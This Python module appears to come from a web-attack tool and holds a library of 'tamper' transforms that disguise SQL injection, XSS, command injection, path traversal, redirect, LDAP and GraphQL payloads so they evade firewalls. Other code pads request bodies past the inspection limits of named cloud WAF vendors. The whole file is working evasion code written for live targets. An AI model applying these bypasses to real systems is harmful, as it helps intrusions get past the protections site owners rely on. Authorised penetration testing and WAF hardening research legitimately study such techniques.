"""Tamper transforms — semantic mutations that keep the attack working.

Unlike encoders (which change representation uniformly), a transform exploits
a *specific* parsing or normalisation discrepancy: SQL inline comments,
whitespace alternatives, case folding, keyword splitting, junk padding, etc.
These are inspired by sqlmap's tamper scripts and public WAF-bypass research,
generalised so they can be chained with each other and with encoders.

Each transform is ``str -> str`` and registered by name. Transforms are
grouped by the attack categories they are most relevant to, so the chain
builder can avoid wasting requests (e.g. SQL comments on an XSS payload).
"""
from __future__ import annotations

import random
import re
from typing import Callable, Dict, List

TRANSFORMS: Dict[str, Callable[[str], str]] = {}
# category -> ordered list of transform names relevant to it
RELEVANT: Dict[str, List[str]] = {}

# deterministic randomness so runs are reproducible
_RNG = random.Random(1337)


def transform(name: str, categories: str = "*"):
    def _reg(fn: Callable[[str], str]) -> Callable[[str], str]:
        TRANSFORMS[name] = fn
        fn.transform_name = name  # type: ignore[attr-defined]
        for cat in categories.split(","):
            RELEVANT.setdefault(cat.strip(), []).append(name)
        return fn

    return _reg


# --------------------------------------------------------------------------
# Generic (apply to any category)
# --------------------------------------------------------------------------
@transform("case_random", "*")
def t_case_random(s: str) -> str:
    return "".join(c.upper() if _RNG.random() > 0.5 else c.lower() for c in s)


@transform("case_upper", "*")
def t_case_upper(s: str) -> str:
    return s.upper()


@transform("space_to_tab", "*")
def t_space_tab(s: str) -> str:
    return s.replace(" ", "\t")


@transform("space_to_newline", "*")
def t_space_newline(s: str) -> str:
    return s.replace(" ", "\n")


@transform("null_byte", "*")
def t_null_byte(s: str) -> str:
    """Append an URL-encoded null byte — truncates naive string scanners."""
    return s + "%00"


@transform("junk_pad_prefix", "*")
def t_junk_prefix(s: str) -> str:
    """Prepend benign junk to push the payload past size-limited inspection."""
    return ("A" * 1024) + s


# --------------------------------------------------------------------------
# SQL injection
# --------------------------------------------------------------------------
@transform("comment_sql_inline", "sqli,nosqli")
def t_sql_inline_comment(s: str) -> str:
    """Replace spaces with MySQL inline comments: ``SELECT`` -> ``SELECT/**/``."""
    return s.replace(" ", "/**/")


@transform("comment_sql_version", "sqli")
def t_sql_version_comment(s: str) -> str:
    """MySQL version-gated comment wrapping of keywords."""
    def wrap(m: re.Match) -> str:
        return "/*!50000{}*/".format(m.group(0))

    return re.sub(
        r"\b(SELECT|UNION|FROM|WHERE|AND|OR|ORDER|GROUP|INSERT|UPDATE|DROP)\b",
        wrap,
        s,
        flags=re.IGNORECASE,
    )


@transform("sql_keyword_split", "sqli")
def t_sql_keyword_split(s: str) -> str:
    """Break keywords with an empty inline comment: ``UNION`` -> ``UNI/**/ON``."""
    for kw in ("UNION", "SELECT", "WHERE", "FROM", "ORDER"):
        mid = len(kw) // 2
        s = re.sub(
            re.escape(kw),
            kw[:mid] + "/**/" + kw[mid:],
            s,
            flags=re.IGNORECASE,
        )
    return s


@transform("sql_equal_to_like", "sqli")
def t_sql_equal_like(s: str) -> str:
    return s.replace("=", " LIKE ")


@transform("sql_space_to_comment_hash", "sqli")
def t_sql_space_hash(s: str) -> str:
    return s.replace(" ", "%23%0a")  # # + newline


# --------------------------------------------------------------------------
# XSS
# --------------------------------------------------------------------------
@transform("xss_case_tags", "xss")
def t_xss_case_tags(s: str) -> str:
    return re.sub(r"(script|img|svg|onerror|onload|alert)",
                  lambda m: "".join(c.upper() if i % 2 else c for i, c in enumerate(m.group(0))),
                  s, flags=re.IGNORECASE)


@transform("xss_null_in_tag", "xss")
def t_xss_null_in_tag(s: str) -> str:
    """Insert a null byte after ``<`` — some filters stop matching the tag."""
    return s.replace("<", "<\x00")


@transform("xss_comment_split", "xss")
def t_xss_comment_split(s: str) -> str:
    """Split the word 'script' with an HTML comment (defeats naive regex)."""
    return re.sub(r"script", "scr<!---->ipt", s, flags=re.IGNORECASE)


@transform("xss_backtick", "xss")
def t_xss_backtick(s: str) -> str:
    return s.replace("(", "`").replace(")", "`")


# --------------------------------------------------------------------------
# Command injection / RCE
# --------------------------------------------------------------------------
@transform("rce_ifs", "rce")
def t_rce_ifs(s: str) -> str:
    """Replace spaces with ${IFS} (shell field separator)."""
    return s.replace(" ", "${IFS}")


@transform("rce_quote_insert", "rce")
def t_rce_quote(s: str) -> str:
    """Insert empty quotes into command names: ``cat`` -> ``c''at``."""
    for cmd in ("cat", "whoami", "id", "ping", "curl", "wget", "nslookup"):
        s = s.replace(cmd, cmd[0] + "''" + cmd[1:])
    return s


@transform("rce_backslash", "rce")
def t_rce_backslash(s: str) -> str:
    for cmd in ("cat", "whoami", "id", "ping"):
        s = s.replace(cmd, "\\".join(cmd))
    return s


# --------------------------------------------------------------------------
# Path traversal / LFI
# --------------------------------------------------------------------------
@transform("lfi_dotdot_encode", "lfi,traversal")
def t_lfi_dotdot(s: str) -> str:
    return s.replace("../", "..%2f").replace("..\\", "..%5c")


@transform("lfi_double_encode", "lfi,traversal")
def t_lfi_double(s: str) -> str:
    return s.replace("../", "..%252f").replace("/", "%252f")


@transform("lfi_nested_traversal", "lfi,traversal")
def t_lfi_nested(s: str) -> str:
    """....// collapses to ../ after one round of naive stripping."""
    return s.replace("../", "....//")


# --------------------------------------------------------------------------
# Structured-body / parser confusion (JSON, XML)
# --------------------------------------------------------------------------
@transform("json_unicode_keys", "nosqli")
def t_json_unicode(s: str) -> str:
    r"""Escape ``$`` operators as $ — backend JSON parser still reads them."""
    return s.replace("$", "\\u0024")


# --------------------------------------------------------------------------
# Open redirect
# --------------------------------------------------------------------------
@transform("redirect_backslash", "redirect")
def t_redirect_backslash(s: str) -> str:
    """Swap forward slashes for backslashes — browsers normalise, WAFs may not."""
    return s.replace("/", "\\")


@transform("redirect_triple_slash", "redirect")
def t_redirect_triple_slash(s: str) -> str:
    return s.replace("//", "///")


@transform("redirect_dot_insert", "redirect")
def t_redirect_dot(s: str) -> str:
    """Insert a trailing dot into the host (evil.com -> evil.com.)."""
    return re.sub(r"(evil\.com)", r"\1.", s)


# --------------------------------------------------------------------------
# LDAP / XPath (quote & operator breakouts)
# --------------------------------------------------------------------------
@transform("ldap_wildcard_pad", "ldapi")
def t_ldap_wildcard(s: str) -> str:
    return s.replace("*", "*%00").replace(")", ")%20")


@transform("xpath_quote_variant", "xpath")
def t_xpath_quote(s: str) -> str:
    """Swap single/double quotes — some filters only key on one."""
    return s.replace("'", '"') if "'" in s else s.replace('"', "'")


# --------------------------------------------------------------------------
# GraphQL — evasion techniques documented in community/PortSwigger WAF-
# evasion write-ups: naive signature WAFs match keyword substrings, but
# GraphQL's grammar tolerates whitespace/alias variation the regex doesn't
# expect, and some introspection blockers key on an exact "__schema"/"__type"
# substring that breaks the moment something harmless is inserted beside it.
# --------------------------------------------------------------------------
@transform("graphql_whitespace_vary", "graphql")
def t_graphql_whitespace(s: str) -> str:
    """Insert GraphQL-insignificant whitespace around braces/parens.

    The GraphQL parser ignores it; a regex-based WAF signature tuned to a
    tight pattern like ``{__schema{`` may not.
    """
    s = re.sub(r"\{", " { ", s)
    s = re.sub(r"\}", " } ", s)
    s = re.sub(r"\(", " ( ", s)
    return s


@transform("graphql_alias_wrap", "graphql")
def t_graphql_alias(s: str) -> str:
    """Wrap the query in a harmless top-level alias.

    Some WAF rules anchor on the query *starting* with a sensitive field
    name; an alias changes what the match sees at that position while the
    query still resolves identically.
    """
    return "{ q: " + s.strip().lstrip("{").rstrip("}") + " }" if s.strip().startswith("{") else s


@transform("graphql_introspection_bypass_char", "graphql")
def t_graphql_introspection_char(s: str) -> str:
    """Insert a zero-effect character after ``__schema``/``__type``.

    A documented introspection-blocker bypass: some blockers match the exact
    substring ``__schema`` / ``__type``; inserting whitespace or an empty
    inline comment between the keyword and its following brace/paren still
    parses as the same field in GraphQL but defeats a naive substring check.
    """
    s = re.sub(r"(__schema)(\s*\{)", r"\1 \2", s)
    s = re.sub(r"(__type)(\s*\()", r"\1 \2", s)
    return s


@transform("graphql_nested_relocate", "graphql")
def t_graphql_nested_relocate(s: str) -> str:
    """Move a bare top-level arg into a nested ``input`` object.

    Several WAAP products only inspect top-level GraphQL arguments for
    injection patterns; nesting the same value inside an input object
    (a pattern real schemas commonly use anyway) can slip past that.
    """
    m = re.match(r"^(\{?\s*\w+)\(([\w]+):(.+)\)(.*)$", s)
    if m:
        field, argname, argval, rest = m.groups()
        return f"{field}(input:{{{argname}:{argval}}}){rest}"
    return s


# --------------------------------------------------------------------------
# Cloud-WAF body-inspection size-limit bypass ("oversize" techniques).
#
# Every major cloud WAF only inspects the FIRST N bytes of a request body —
# the rest passes straight to the origin unexamined. Pad the body past that
# cutoff and the real payload is never seen. Documented, vendor-confirmed
# limits (not a guess):
#   - AWS WAF: hard 8 KiB limit on Application Load Balancer / AppSync (not
#     configurable there); 16 KiB default (configurable up to 64 KiB) on
#     CloudFront/API Gateway/Cognito/App Runner/Verified Access.
#     https://docs.aws.amazon.com/waf/latest/developerguide/waf-oversize-request-components.html
#   - Google Cloud Armor: inspects up to 64 KiB by default, configurable
#     DOWN to 8/16/32/48 KiB — never up. A body larger than the configured
#     limit (commonly still 8 KiB in many real deployments, per Kloudle's
#     and 0xcriminal's published GCP/AWS bypass write-ups) is simply not
#     inspected past that point.
#     https://docs.cloud.google.com/armor/docs/content-parsing
#   - Cloudflare: historically 8 KiB (free) / 128 KiB (Enterprise); as of
#     Cloudflare's Dec 2025 changelog, raised toward 1 MiB on paid/enterprise
#     zones (figures vary by plan/date — always re-verify against the live
#     target with this technique rather than trusting any one number).
#     https://developers.cloudflare.com/changelog/2025-12-05-waf-max-payload-size-change/
#
# These are registered under category "oversize", not "*" — they are opt-in
# only (via --oversize on `bypass`/`scan`), never combined automatically,
# since a single probe here can be ~1 MB. See docs/RESEARCH_AND_ROADMAP.md.
# --------------------------------------------------------------------------
def _make_oversize_pad(name: str, cutoff_bytes: int, categories: str = "oversize"):
    @transform(name, categories)
    def _pad(s: str, _cutoff=cutoff_bytes) -> str:
        return ("A" * (_cutoff + 256)) + s
    _pad.__doc__ = (
        f"Pad with {cutoff_bytes + 256} junk bytes so the real payload starts "
        f"past the documented {cutoff_bytes // 1024} KiB body-inspection cutoff."
    )
    return _pad


oversize_pad_8kb = _make_oversize_pad("oversize_pad_8kb", 8 * 1024)
oversize_pad_16kb = _make_oversize_pad("oversize_pad_16kb", 16 * 1024)
oversize_pad_32kb = _make_oversize_pad("oversize_pad_32kb", 32 * 1024)
oversize_pad_64kb = _make_oversize_pad("oversize_pad_64kb", 64 * 1024)
oversize_pad_128kb = _make_oversize_pad("oversize_pad_128kb", 128 * 1024)
oversize_pad_1mb = _make_oversize_pad("oversize_pad_1mb", 1024 * 1024)

OVERSIZE_TRANSFORMS: List[str] = [
    "oversize_pad_8kb", "oversize_pad_16kb", "oversize_pad_32kb",
    "oversize_pad_64kb", "oversize_pad_128kb", "oversize_pad_1mb",
]


def mutate_names() -> List[str]:
    return list(TRANSFORMS)
